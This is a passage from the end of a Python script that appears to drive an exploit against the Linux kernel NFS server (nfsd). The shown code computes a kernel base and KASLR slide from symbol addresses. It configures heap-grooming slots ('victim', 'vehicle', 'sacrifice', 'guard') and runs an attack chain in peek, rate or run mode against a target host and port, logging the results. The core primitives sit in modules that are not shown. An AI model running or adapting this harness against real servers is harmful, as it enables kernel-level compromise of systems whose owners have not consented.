                nfsd_base=hx((E.SYMS.get("nfsd4_conn_lost") or 0) & ~0xFFFFF))
    return 0


def main():
    p = Z.make_params(HOST, PORT, victim_slots=SLOTS, vehicle_slots=SLOTS,
                      nfsd_threads=8, temp_conn_cap=20,
                      maxresp_cached=Z.MAXRESP_CACHED, min_pairs=8,
                      discovery_marks=48, arm_off=Z.ARM_OFF_DEF)
    ch = Z5.SafeChain(p, log=log, fill=FILL, sacrifice=SAC, guard=GUARD)
    rec("env", host=HOST, port=PORT, mode=MODE, kc=E.KCX.on, fill=FILL,
        warm=WARM,
        guard=GUARD, sac=SAC, nconn=NCONN, ncs=NCS, prime=PRIME,
        arm_ot=hx(ARM_OT), victims=VICTIMS, trace=TRACE_BINDS, force=FORCE,
        text=hx(E.SYMS.get("_text")), slide_truth=hx(slide_truth()),
        nfsd4_conn_lost=hx(E.SYMS.get("nfsd4_conn_lost")),
        jsonl=JSONL)
    rc = 9
    t0 = time.time()
    try:
        if MODE == "peek":
            rc = mode_peek(ch)
        elif MODE == "rate":
            rc = mode_rate(ch)
        else:
            rc = mode_run(ch)
    except Exception as exc:                              # noqa: BLE001
        import traceback
        traceback.print_exc()
        rec("abort", error=repr(exc)[:400])
        rc = 1
    finally:
        rec("done", rc=rc, seconds=round(time.time() - t0, 1),
            rpc=ch.stats, marks=ch.marks)
    return rc


if __name__ == "__main__":
    sys.exit(main())
